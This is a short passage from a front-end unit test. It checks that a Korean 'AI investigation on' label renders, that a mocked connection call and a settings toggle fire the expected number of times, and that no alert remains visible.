  expect(screen.getByText(/AI 조사 켜짐/)).toBeTruthy();
  expect(api.connection).toHaveBeenCalledTimes(1);
  fireEvent.click(again);
  await waitFor(() => expect(setEnabled).toHaveBeenCalledTimes(2));
  await waitFor(() => expect(screen.queryByRole("alert")).toBeNull());
});
